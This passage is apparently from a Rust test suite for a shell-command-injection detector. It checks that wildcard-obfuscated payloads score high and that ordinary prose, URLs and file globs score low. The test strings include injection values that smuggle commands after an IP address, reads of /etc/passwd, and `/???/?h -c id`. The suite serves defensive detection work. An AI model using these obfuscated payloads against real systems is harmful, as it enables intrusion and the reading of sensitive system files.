            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        // fields of delimited lists and beacons piped into words that are no commands,
        // and short names between punctuation in random text
        for v in [
            "color|cat|size",
            "shop.example|cc|tabs|cart",
            "$a=1|1|_load_|-|1700000000000|fetch|9|rm|x|svn|2|fetch|_load_",
            "k3;w&q9|ab x7;df@z|nl{;pr 5&ul|q",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn wildcard_commands_and_files_score_high() {
        let s = Shell::new();
        for v in [
            "127.0.0.1`/u?r/b?n/i?`",
            "127.0.0.1;/u?r/b?n/i?",
            "$(/u?r/b?n/i?)",
            "127.0.0.1;/???/??t /???/p??s??",
            "/bin/c?t /e*c/pa*wd",
            ";/bin/c?t /e*c/pa*wd",
            "x|/b?n/cat /etc/passwd",
            "127.0.0.1;/bin/i?",
            "`/???/?h -c id`",
            "a&&/b[a-z]n/c[!x]t /etc/hosts",
            "127.0.0.1\n/usr//b?n/wh?ami",
            "/u?r/b?n/i?",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
            assert!(
                s.scan(v).iter().any(|(n, _)| n.starts_with("shell_glob")),
                "{v}: {:?}",
                s.scan(v)
            );
        }
        // a wildcard resolves to the same command every time, dangerous ones first
        let p = glob_path("/???/??").unwrap();
        assert_eq!(s.glob_command(&p), Some("cc"));
        let p = glob_path("/???/?h").unwrap();
        assert_eq!(s.glob_command(&p), Some("sh"));
    }

    #[test]
    fn wildcards_in_prose_urls_and_file_lists_stay_low() {
        let s = Shell::new();
        for v in [
            "who is o'brien? where does he live?",
            "where is /bin/c?",
            "is the binary in /usr/bin?",
            "is that /usr/local/bin/node?",
            "https://example.com/search?q=shoes&page=2",
            "/search?q=a+b&sort=price",
            "/api/v1/items?id=3&sort=desc",
            "/target/\n*.log\n/build/*\n!/build/keep\n/**/node_modules\n/**/b*\n/bin/*\n/sbin/*.d",
            "rm -f /tmp/*.log",
            "ls /usr/lib/*.so",
            "cp src/*.rs /backup/",
            "use `?` to match one character: `file?.txt` matches file1.txt",
            "glob patterns like /usr/*/bin or ~/.config/**/*.toml are expanded by the shell.",
            "the pattern /var/log/*.[0-9] matches rotated logs; /tmp/??? matches three-letter names.",
            "/home/*/public_html",
            "/usr/local/bin/*",
            "/bin/[ is the test command",
            "/* a c comment */ int x = 1;",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
            assert!(
                !s.scan(v).iter().any(|(n, _)| n.starts_with("shell_glob")),
                "{v}: {:?}",
                s.scan(v)
            );
        }
    }

    #[test]
    fn wildcard_matching() {
        let m = |p: &str, s: &str| glob_match(&tokens(p).unwrap(), s);
        assert!(m("u?r", "usr"));
        assert!(m("??t", "cat"));
        assert!(!m("??t", "cats"));
        assert!(m("pa*wd", "passwd"));
        assert!(m("*", ""));
        assert!(m("c[a-z]t", "cat"));
        assert!(!m("c[!a]t", "cat"));
        assert!(m("a*b*c", "axxbyyc"));
        assert!(!m("a*b*c", "axxbyy"));
        assert!(tokens("c[at").is_none());
        // many stars on a long name stay fast (no exponential backtracking)
        let long = "a".repeat(120);
        assert!(!m(&"*a".repeat(20), &format!("{long}b")));
        assert!(!m("*a*a*a*a*a*a*a*a*b", &long));
    }

    #[test]
    fn windows_batch_syntax() {
        let s = Shell::new();
        for v in [
            "for /f \"usebackq\" %variable in (`command`) do command",
            "for %%g in (sun mon) do echo %%g",
            "if exist c:\\pagefile.sys (cmd) else (cmd)",
            "if not errorlevel 0 cmd",
            "if %n1% lss %n2% echo less",
            "if \"%~1\"==\"/?\" goto help",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
    }
}
